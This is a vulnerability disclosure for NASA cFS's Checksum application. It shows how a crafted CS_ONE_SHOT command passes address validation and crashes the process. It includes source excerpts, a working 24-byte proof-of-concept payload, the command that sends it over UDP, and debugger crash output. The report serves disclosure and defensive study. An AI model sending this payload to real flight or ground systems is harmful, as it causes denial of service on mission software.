### Overview

- Vendor : NASA Core Flight System
- Product : cFS Checksum application
- Version : v7.0.2-rc1, commit 63b6f8d
- Vulnerability Class : Improper Input Validation (CWE-20)

### Description

A vulnerability was identified in the Checksum application's `CS_ONE_SHOT` command path in NASA cFS (v7.0.2-rc1, commit 63b6f8d). `CS_OneShotCmd()` relies on `CFE_PSP_MemValidateRange()` to validate the caller-supplied address and size before starting the OneShot child task. The pc-linux PSP registers the entire address space from 0 through `SIZE_MAX` as RAM, and its range test rejects only integer wrap. A `CS_ONE_SHOT` command can therefore supply the 64-bit address `0xABABABABABABABAB` and a nonzero size, pass validation and start asynchronous checksum computation. The child task dereferences the invalid address in `CFE_ES_CalculateCRC()` at `cs_compute.c:796`, causing SIGSEGV and terminating the cFS process. The result applies to the pc-linux memory configuration and its CI_LAB UDP command entry point.

### Vulnerability details

`apps/cs/fsw/src/cs_cmds.c:497-534` — the command validates the range and, on success, saves the address and creates the child task:

```c
Status = CFE_PSP_MemValidateRange(CmdPtr->Payload.Address, CmdPtr->Payload.Size, CFE_PSP_MEM_ANY);

if (Status == CFE_SUCCESS)
{
    if (CS_AppData.HkPacket.Payload.RecomputeInProgress == false
        && CS_AppData.HkPacket.Payload.OneShotInProgress == false)
    {
        CS_AppData.HkPacket.Payload.LastOneShotAddress = CmdPtr->Payload.Address;
        CS_AppData.HkPacket.Payload.LastOneShotSize    = CmdPtr->Payload.Size;
        ...
        Status = CFE_ES_CreateChildTask(&ChildTaskID,
                                        CS_ONESHOT_TASK_NAME,
                                        CS_OneShotChildTask,
```

`apps/cs/config/default_cs_msgdefs.h:120-126` — on this build `CFE_ES_MemAddress_t` is a 64-bit address, followed by two 32-bit values:

```c
typedef struct
{
    CFE_ES_MemAddress_t Address;
    uint32              Size;
    uint32 MaxBytesPerCycle;
} CS_OneShotCmd_Payload_t;
```

`psp/fsw/shared/src/cfe_psp_memrange.c:35-54` — validation computes `Address + Size` and rejects only a wrapped end address:

```c
cpuaddr EndAddressToTest = Address + Size;
...
if (EndAddressToTest < StartAddressToTest)
{
    return CFE_PSP_INVALID_MEM_RANGE;
}
```

`psp/fsw/pc-linux/src/cfe_psp_memory.c:630-635` — the pc-linux memory table accepts every address in the CPU address range:

```c
CFE_PSP_MemRangeSet(0, CFE_PSP_MEM_RAM, 0, SIZE_MAX, CFE_PSP_MEM_SIZE_DWORD, CFE_PSP_MEM_ATTR_READWRITE);
```

`apps/cs/fsw/src/cs_compute.c:787-803` — the child task passes the saved address directly to the CRC routine:

```c
NumBytesRemainingCycles = CS_AppData.HkPacket.Payload.LastOneShotSize;
FirstAddrThisCycle      = CS_AppData.HkPacket.Payload.LastOneShotAddress;
MaxBytesPerCycle        = CS_AppData.HkPacket.Payload.LastOneShotMaxBytesPerCycle;

while (NumBytesRemainingCycles > 0)
{
    NumBytesThisCycle = ((MaxBytesPerCycle < NumBytesRemainingCycles) ? MaxBytesPerCycle : NumBytesRemainingCycles);

    NewChecksumValue = CFE_ES_CalculateCRC((void *)(FirstAddrThisCycle),
                                           NumBytesThisCycle,
                                           NewChecksumValue,
                                           CS_DEFAULT_ALGORITHM);
```

### PoC

The complete 24-byte CCSDS command sent to the CI_LAB UDP port is:

```text
18 9f c0 00 00 11 02 ab ab ab ab ab ab ab ab ab
ab ab ab ab ab ab ab ab ab
```

The first six bytes are the message ID, sequence control and CCSDS length. Byte 6 is the command code `0x02`; byte 7 is the checksum. The payload starts at offset 8:

| offset | field | value |
|---|---|---|
| 8-15 | `Address`, little-endian host representation | `0xABABABABABABABAB` |
| 16-19 | `Size` | `0xABABABAB` |
| 20-23 | `MaxBytesPerCycle` | `0xABABABAB` |

The declared CCSDS length is `0x0011`, corresponding to 24 total bytes, which matches the expected `CS_ONE_SHOT` command length. Send the attached `poc/poc.bin` once to UDP port 1234 of a freshly started instance:

```bash
python3 poc/send_poc.py 1234 poc/poc.bin
```

### Observation

The command passes `CS_VerifyCmdLength()` and `CFE_PSP_MemValidateRange()`. GDB shows the PSP validation status `0` and the OneShot task receives the invalid address. The process then stops in that task:

```text
Thread 28 "CS_OneShotTask" received signal SIGSEGV
#0 CFE_ES_ComputeCRC_Algo_16_ARC  cfe_es_crc.c:84
#1 CFE_ES_CalculateCRC
#2 CS_OneShotChildTask            cs_compute.c:796
#3 CFE_ES_TaskEntryPoint
```

At the crash, `DataPtr=0xabababababababab` and `DataLength=2880154539` (`0xABABABAB`). The faulting instruction is `movzbl (%rax),%eax`, an invalid read. Independent runs without GDB also terminate the `core-cpu1` process with return code -11.

A control command using a valid EEPROM address, `Size=16` and `MaxBytesPerCycle=16` completes the OneShot computation normally and leaves the process running.

The following captures show the actual replay and the diagnostic output described above.

![CS OneShot task stops at the invalid-address CRC operation](image/CS_ONE_SHOT_invalid_address/poc_20261221.png)

![CS OneShot task stops at the invalid-address CRC operation (2)](image/CS_ONE_SHOT_invalid_address/poc_20261221_plain.png)

### References

- https://github.com/nasa/cFS (NASA Core Flight System upstream)
